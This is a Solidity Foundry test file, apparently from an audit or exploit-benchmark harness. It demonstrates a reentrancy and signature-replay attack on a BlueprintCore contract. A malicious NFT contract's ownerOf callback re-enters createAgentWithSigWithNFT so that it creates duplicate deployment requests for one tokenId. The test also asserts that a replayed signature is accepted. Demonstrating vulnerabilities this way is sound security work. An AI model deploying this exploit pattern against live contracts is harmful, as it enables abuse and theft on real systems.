// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract MalNFT_9112_L04_r1 {
    BlueprintCore public bp;
    address public signer;
    bytes public sig2;
    bytes32 public projectId2;
    uint256 public reentryTokenId;
    bytes32 public innerRequestId;
    string public proposal = "prop";
    string public url = "https://x";

    constructor(BlueprintCore b) {
        bp = b;
    }

    function setAttack(bytes32 p2, bytes memory s2, address sg, uint256 tid) external {
        projectId2 = p2;
        sig2 = s2;
        signer = sg;
        reentryTokenId = tid;
    }

    // selector matches IERC721.ownerOf; invoked by Payment.checkNFTOwnership
    function ownerOf(uint256 id) external view returns (address) {
        if (id == reentryTokenId) {
            // re-enter with a second signed request for the SAME tokenId
            try bp.createAgentWithSigWithNFT(projectId2, proposal, address(0), url, sig2, reentryTokenId) returns (
                bytes32 rid
            ) {
                innerRequestId = rid; // would need non-static context; records success if reachable
            } catch {}
        }
        return signer;
    }

    function balanceOf(address) external pure returns (uint256) {
        return 1;
    }
    function transferFrom(address, address, uint256) external {}
    function approve(address, uint256) external {}
    function getApproved(uint256) external pure returns (address) {
        return address(0);
    }
    function setApprovalForAll(address, bool) external {}
    function isApprovedForAll(address, address) external pure returns (bool) {
        return false;
    }
    function safeTransferFrom(address, address, uint256) external {}
    function safeTransferFrom(address, address, uint256, bytes calldata) external {}
    function supportsInterface(bytes4) external pure returns (bool) {
        return false;
    }
}

contract Exploit_9112_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // admin must configure the attacker's NFT contract

        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);
        _attacker(attacker);

        MalNFT_9112_L04_r1 malNFT = new MalNFT_9112_L04_r1(BlueprintCore(address(blueprint)));
        _attacker(address(malNFT));
        blueprint.setNFTContractAddress(address(malNFT)); // owner = address(this)

        string memory prop = "prop";
        string memory srv = "https://x";
        bytes32 projectId1 = bytes32(uint256(0x1001));
        bytes32 projectId2 = bytes32(uint256(0x1002));

        bytes32 d1 = blueprint.getRequestDeploymentDigest(projectId1, prop, srv);
        (uint8 v1, bytes32 r1, bytes32 s1) = vm.sign(pk, d1);
        bytes memory sig1 = abi.encodePacked(r1, s1, v1);

        bytes32 d2 = blueprint.getRequestDeploymentDigest(projectId2, prop, srv);
        (uint8 v2, bytes32 r2, bytes32 s2) = vm.sign(pk, d2);
        bytes memory sig2 = abi.encodePacked(r2, s2, v2);

        malNFT.setAttack(projectId2, sig2, attacker, 1);

        // Outer signed request; the NFT callback attempts the reentrant duplicate
        vm.startPrank(attacker);
        bytes32 rid1 = blueprint.createAgentWithSigWithNFT(projectId1, prop, address(0), srv, sig1, 1);

        // HARM: duplicate deployment request from the SAME NFT tokenId via callback reentry
        assertTrue(malNFT.innerRequestId() != 0, "no duplicate agent created via NFT callback reentry");
        assertTrue(malNFT.innerRequestId() != rid1, "reentrant requestID identical");
        assertTrue(
            uint256(blueprint.requestDeploymentStatus(malNFT.innerRequestId()).status) != 0,
            "reentrant request not registered"
        );

        // Secondary: plain sequential replay of the identical signature
        bool ok2 = false;
        try blueprint.createAgentWithSigWithNFT(projectId1, prop, address(0), srv, sig1, 1) returns (bytes32) {
            ok2 = true;
        } catch {}
        assertTrue(ok2, "same-signature replay blocked");
        vm.stopPrank();
    }
}
